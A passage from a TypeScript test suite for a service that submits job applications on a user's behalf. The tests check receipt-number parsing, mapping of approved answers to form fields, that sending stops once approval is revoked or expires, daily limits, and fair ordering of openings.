    ok.replace('submitted.', 'submitted...'),
    `${ok}?`,
    ok.replace('Engineer.', 'Engineer?'),
    `${ok}\nPlease start over`,
    `${ok}\nTest environment`,
    'Application received for T. Confirmation number: LV-1',
    'Once your application was received we write. Tools Engineer. Confirmation number: LV-1',
  ])('no: %s', (t) => expect(readAnswer(t, b)).toBeNull());
  it('keeps the words of the site, all of them', () => {
    const t =
      'Hazel Example\nApplication  submitted!\nTools Engineer\nConfirmation number: LV-1\nWe will be in touch.';
    expect(readAnswer(t, b)!.text).toBe(t.replace('  ', ' '));
  });
  it('for a title with other signs in it, or an employer with a dot', () => {
    const other = { title: 'Sr. C++ Engineer (Tools)', employer: 'Hazel Inc.' };
    const t = `Application received for ${other.title} at ${other.employer}\nConfirmation number: LV-1`;
    expect(readAnswer(t, other)?.receipt_id).toBe('LV-1');
    expect(readAnswer(t.replace('(Tools)', '(Data)'), other)).toBeNull();
  });
  it('gives the number as it was written, also with a name in it', () => {
    const at = { title: 'Tools Engineer', employer: 'Hazel' };
    for (const id of ['HAZEL-1234', 'T-1234', 'E-1234', '12-Hazel-9']) {
      const t = `Application submitted. Tools Engineer. Confirmation number: ${id}`;
      expect(readAnswer(t, at)).toEqual({ receipt_id: id, text: t });
      expect(readAnswer(t, at, `Your last one was ${id}`)).toBeNull();
      expect(readAnswer(t, at, 'Your last one was X-1234')).not.toBeNull();
    }
  });
  it('not when the form said it before', () => expect(readAnswer(ok, b, ok)).toBeNull());
});

it('works out what is sent from the approved version alone', () => {
  const control = (field_id: string, over: object) => ({
    field_id,
    name: field_id,
    type: 'text',
    on: true,
    label: null,
    value: null,
    options: null,
    blank: [''],
    ...over,
  });
  const radio = (label: string, value: string, over = {}) =>
    control('move', { type: 'radio', label, value, blank: [], ...over });
  const entry = (field_id: string, value: string | string[] | null) => ({
    field_id,
    question: field_id,
    value,
    authority: { by: 'refusal_policy' as const },
  });
  const options = [
    { label: 'Pick one', value: '', on: true },
    { label: 'Decline', value: 'x-9', on: true },
  ];
  const of = (wire: ReturnType<typeof control>[], entries: ReturnType<typeof entry>[]) =>
    approvedPairs({
      entries,
      resume: { display_name: 'resume.pdf' },
      form: {
        wire,
        hidden: [
          { name: 'origin', value: 'board' },
          { name: 'off', value: null },
        ],
      },
    });
  const wire = [
    control('cv', { type: 'file' }),
    control('name', {}),
    control('site', {}),
    control('eeo', { type: 'select-one', options }),
    radio('Yes', 'y1'),
    radio('No', 'n1'),
  ];
  const entries = [
    entry('cv', null),
    entry('name', 'Robin'),
    entry('eeo', 'Decline'),
    entry('move', 'No'),
  ];
  expect(of(wire, entries)).toEqual([
    ['origin', 'board'],
    ['cv', 'resume.pdf'],
    ['name', 'Robin'],
    ['site', ''],
    ['eeo', 'x-9'],
    ['move', 'n1'],
  ]);
  // An answer without a place, with a place that is switched off, or with two.
  expect(of(wire.slice(0, 5), entries)).toBeNull();
  expect(of([...wire.slice(0, 5), radio('No', 'n1', { on: false })], entries)).toBeNull();
  expect(of([...wire, radio('No', 'n2')], entries)).toBeNull();
  // An option without words is no answer, not even to an empty one.
  const mute = control('mute', {
    type: 'select-one',
    options: [{ label: '', value: '2', on: true }],
  });
  expect(of([...wire, mute], [...entries, entry('mute', '')])).toBeNull();
  // Something set that nobody approved, and a name that two parts share.
  expect(of([...wire, control('list', { blank: ['', 'news'] })], entries)).toBeNull();
  const box = (blank: string[]) =>
    control('box', { type: 'checkbox', label: '', value: '', blank });
  expect(of([...wire, box([''])], entries)).toBeNull();
  expect(of([...wire, box([])], entries)).toHaveLength(6);
  expect(of([...wire, control('other', { name: 'origin' })], entries)).toBeNull();
});

it('keeps the number of the site in the receipt, the history and the file', async () => {
  const r = await ready();
  // An employer of one word, which the site uses in its numbers.
  await env.owner.query("update organizations set name = 'Juniper' where tenant_id = $1", [
    r.d.handle.tenantId,
  ]);
  const p = await r.prepare();
  expect(p.body.employer).toBe('Juniper');
  end.answer = { status: 200, body: RECEIVED.replace('LV-20417', 'JUNIPER-1234') };
  expect(await sendApplication(r.d, await r.approve())).toMatchObject({ state: 'acknowledged' });
  const [a] = await r.attempts();
  expect(a!.receipt!.receipt_id).toBe('JUNIPER-1234');
  const entry = await ledger.getActivityDetail(r.d.handle, r.d.userId, a!.activity_id!);
  expect(entry.revisions[0]!.facts.description).toMatch(/receipt JUNIPER-1234\.$/);
  const { rows } = await env.owner.query<{ id: string }>(
    "select id from ledger_evidence where tenant_id = $1 and label = 'receipt'",
    [r.d.handle.tenantId],
  );
  const file = await ledger.openEvidence(
    r.d.handle,
    r.d.userId,
    r.d.evidenceRoot,
    rows[0]!.id,
    r.d,
  );
  let text = '';
  for await (const part of file.stream) text += String(part);
  expect(text).toContain('Receipt number: JUNIPER-1234\n');
  expect(text).toContain('Confirmation number: JUNIPER-1234\n');
});

describe('taken back while the form is filled in', () => {
  const ALLOW = {
    employers: 'verified',
    items: [
      { section: 'facts', id: 'my-name' },
      { section: 'facts', id: 'my-mail' },
      { section: 'answers', id: 'move' },
    ],
    per_day: 5,
    days: 7,
  };
  type R = Awaited<ReturnType<typeof ready>>;
  const give = async ({ d }: R) => {
    const { version } = await apps.grantOptions(d.handle, d.userId, d);
    await apps.grant(d.handle, d.userId, { version, ...ALLOW }, d);
  };
  const granted = async (r: R) => {
    await give(r);
    const p = await r.prepare();
    const { handle: h, userId: u } = r.d;
    const { run } = await discovery.claimRun(h, u, 's0', r.d);
    await discovery.finishRun(h, u, run!, 'finished', r.d);
    const pass = await apps.claimPass(h, u, r.d);
    return (await apps.authorizeByGrant(h, u, p.id, pass!, r.d)).id;
  };
  const byOwner = async (r: R) => (await r.approve()).authorization_id;
  const short = async (r: R) => {
    const p = await r.prepare();
    const expires_at = new Date(r.d.now().getTime() + 5 * 60_000).toISOString();
    const said = { sha256: p.sha256, expires_at };
    return (await apps.authorize(r.d.handle, r.d.userId, p.id, said, r.d)).id;
  };
  it.each<[string, (r: R) => Promise<string>, (r: R, id: string) => unknown, string | null]>([
    ['nothing happens', granted, () => {}, null],
    [
      'the permission is turned off',
      granted,
      (r) => apps.revokeGrant(r.d.handle, r.d.userId, r.d),
      'not_authorized',
    ],
    ['the permission is replaced', granted, give, 'not_authorized'],
    [
      'the approval is taken back',
      byOwner,
      (r, id) => apps.revoke(r.d.handle, r.d.userId, id, r.d),
      'not_authorized',
    ],
    ['its time runs out', short, (r) => r.later(6 * 60_000), 'not_authorized'],
  ])('%s', async (_n, word, change, detail) => {
    // The page waits a moment after the button, with everything typed.
    page.script = `document.forms[0].addEventListener('submit', (e) => {
      e.preventDefault(); setTimeout(() => e.target.submit(), 1500); });`;
    const r = await ready();
    const authorization_id = await word(r);
    const going = sendApplication(r.d, { authorization_id, per_day: 5 });
    // The check before typing has passed once this is on record.
    for (let i = 0; i < 200 && (await r.attempts())[0]?.state !== 'sending'; i++)
      await new Promise((go) => setTimeout(go, 20));
    expect((await r.attempts())[0]).toMatchObject({ state: 'sending' });
    await change(r, authorization_id);
    const sent = await going;
    if (detail === null) {
      expect([sent.state, posts().length]).toEqual(['acknowledged', 1]);
      return;
    }
    expect(sent).toMatchObject({ state: 'not_sent', detail });
    expect([posts(), carries(), await r.history()]).toEqual([[], [], []]);
  });

  /** More verified openings of the same employer, the oldest first, and a run to follow. */
  const several = async (n: number) => {
    const r = await ready();
    const all = [r.lead];
    for (let i = 2; i <= n; i++) {
      const url = LEVER.url.replace(/1$/, String(i));
      // The order of the leads is the one of the real clock.
      const lead = await addLead(r.o, r.d, url);
      await verifyAll(r.o, r.d, lead, { ...LEVER, url });
      const v = await verification.verify(r.o.handle, r.o.userId, lead.id, r.d);
      expect(v.standing).toBe('verified');
      all.push(lead.id);
    }
    await give(r);
    let runs = 0;
    const discover = async () => {
      const { run } = await discovery.claimRun(r.o.handle, r.o.userId, `s${++runs}`, r.d);
      await discovery.finishRun(r.o.handle, r.o.userId, run!, 'finished', r.d);
    };
    const waiting = () => apps.waitingOpenings(r.o.handle, r.o.userId, r.d);
    return { r, all, discover, waiting };
  };
  const QUESTION = '<label>Shoe size ✱ <input name="shoe" required></label>';
  const opened = () =>
    end.got.filter((g) => g.method === 'GET' && /apply$/.test(g.path)).map((g) => g.path.at(-7));

  it('gives every opening its turn, though the first ones stay unresolved', async () => {
    const { r, all, discover, waiting } = await several(4);
    end.page = (path: string) => ({
      ...page,
      fields: path.endsWith('4/apply') ? MOVE : MOVE + QUESTION,
    });
    await discover();
    expect((await sendCovered(r.d, 2)).sort()).toEqual([
      'left for next time: 2',
      'needs you: 2',
      'verified: 4',
    ]);
    expect([opened(), posts()]).toEqual([['1', '2'], []]);
    expect((await waiting()).map((w) => w.lead_id)).toEqual([all[1], all[0]]);
    end.got = [];
    await discover();
    expect(await sendCovered(r.d, 2)).toContain('acknowledged: 1');
    expect(posts().map((g) => g.path.at(-7))).toEqual(['4']);
    expect(new Set(opened())).toEqual(new Set(['3', '4']));
    // Then those whose turn was longest ago.
    end.got = [];
    await discover();
    await sendCovered(r.d, 2);
    expect(opened()).toEqual(['1', '2']);
    expect((await waiting()).map((w) => w.lead_id).sort()).toEqual(all.slice(0, 3).sort());
  });
  it('keeps the turn of one that the limit of the day stopped', async () => {
    const { r, discover } = await several(3);
    const { version } = await apps.grantOptions(r.d.handle, r.d.userId, r.d);
    await apps.grant(r.d.handle, r.d.userId, { version, ...ALLOW, per_day: 1 }, r.d);
    await discover();
    expect((await sendCovered(r.d)).sort()).toEqual([
      'acknowledged: 1',
      'left for next time: 1',
      'not sent: 1',
      'verified: 3',
    ]);
    const turns = await apps.lastTurns(r.d.handle, r.d.userId);
    expect([turns.size, posts().length]).toEqual([1, 1]);
  });
  it('names each opening that failed, beside one that was sent', async () => {
    const { r, all, discover, waiting } = await several(3);
    const SALARY = 'What salary do you expect?';
    await r.answerToo(SALARY, '100000');
    for (const lead of all) await verification.verify(r.d.handle, r.d.userId, lead, r.d);
    await give(r);
    end.page = (path: string) => ({
      ...page,
      fields: path.endsWith('1/apply')
        ? `${MOVE}<div class="captcha"></div>`
        : path.endsWith('2/apply')
          ? `${MOVE}<label>${SALARY} ✱ <input name="salary" required></label>`
          : MOVE,
    });
    await discover();
    expect((await sendCovered(r.d)).sort()).toEqual([
      'acknowledged: 1',
      'not prepared: 1',
      'not sent: 1',
      'verified: 3',
    ]);
    const list = await waiting();
    expect(list).toMatchObject([
      { lead_id: all[1], result: 'not_sent', why: 'item not covered', asks: [SALARY] },
      {
        lead_id: all[0],
        packet_id: null,
        result: 'not_prepared',
        why: 'the form asks to prove a person is there',
      },
    ]);
    expect(JSON.stringify(list)).not.toMatch(/100000|Placeholder|robin/i);
  });
  it('lets a worker that slept through its time neither send nor finish', async () => {
    const { r, discover } = await several(2);
    await discover();
    const real = apps.prepare;
    let other: apps.PassHold | null = null;
    vi.spyOn(apps, 'prepare').mockImplementationOnce(async (...a) => {
      const p = await real(...a);
      r.later(16 * 60_000);
      other = await apps.claimPass(r.d.handle, r.d.userId, r.d);
      return p;
    });
    expect(await sendCovered(r.d)).toEqual(['another run has taken this pass over']);
    vi.restoreAllMocks();
    expect(other).not.toBeNull();
    expect([posts(), await r.attempts()]).toEqual([[], []]);
    const now = await apps.latestPass(r.d.handle, r.d.userId);
    expect(now).toMatchObject({ finished_at: null, counts: {} });
    expect(await apps.finishPass(r.d.handle, r.d.userId, other!, {}, r.d)).toBe(true);
  });
  it('sends nothing for a worker that lost the pass after it was allowed to', async () => {
    const { r, discover } = await several(1);
    await discover();
    const real = apps.authorizeByGrant;
    let other: apps.PassHold | null = null;
    vi.spyOn(apps, 'authorizeByGrant').mockImplementationOnce(async (...a) => {
      const word = await real(...a);
      r.later(16 * 60_000);
      other = await apps.claimPass(r.d.handle, r.d.userId, r.d);
      return word;
    });
    expect(await sendCovered(r.d)).toEqual(['another run has taken this pass over']);
    vi.restoreAllMocks();
    expect(other).not.toBeNull();
    expect([posts(), carries(), await r.attempts()]).toEqual([[], [], []]);
    // The job is still there for whoever goes on with the pass.
    r.later(16 * 60_000);
    expect(await sendCovered(r.d)).toContain('acknowledged: 1');
    expect(posts()).toHaveLength(1);
  });
  it('goes on with the forms that are left of the pass, not with 25 more', async () => {
    const { r, discover } = await several(3);
    page.fields = MOVE + QUESTION;
    await discover();
    const { handle: h, userId: u } = r.d;
    const a = await apps.claimPass(h, u, r.d);
    for (let i = 0; i < 24; i++) expect(await apps.takeForm(h, u, a!, 25, r.d)).toBe('taken');
    r.later(16 * 60_000);
    expect((await sendCovered(r.d)).sort()).toEqual([
      'left for next time: 2',
      'needs you: 1',
      'verified: 3',
    ]);
    expect(opened()).toEqual(['1']);
    // The next pass has its own 25, and those that were left come first.
    end.got = [];
    await discover();
    expect(await sendCovered(r.d)).toContain('needs you: 3');
    expect(opened()).toEqual(['2', '3', '1']);
  });
  it('has one current reason for a job that failed, then waited, then was sent', async () => {
    const { r, all, discover, waiting } = await several(1);
    const seen = async () => (await waiting()).map((w) => [w.lead_id, w.result]);
    vi.spyOn(verification, 'currentDecision').mockRejectedValueOnce(new Error('not read'));
    await discover();
    expect(await sendCovered(r.d)).toEqual(['failed: 1']);
    vi.restoreAllMocks();
    expect([await seen(), opened()]).toEqual([[[all[0], 'failed']], []]);
    page.fields = MOVE + QUESTION;
    await discover();
    await sendCovered(r.d);
    expect(await seen()).toEqual([[all[0], 'needs_you']]);
    page.fields = MOVE;
    await discover();
    expect(await sendCovered(r.d)).toContain('acknowledged: 1');
    expect(await seen()).toEqual([]);
  });
});
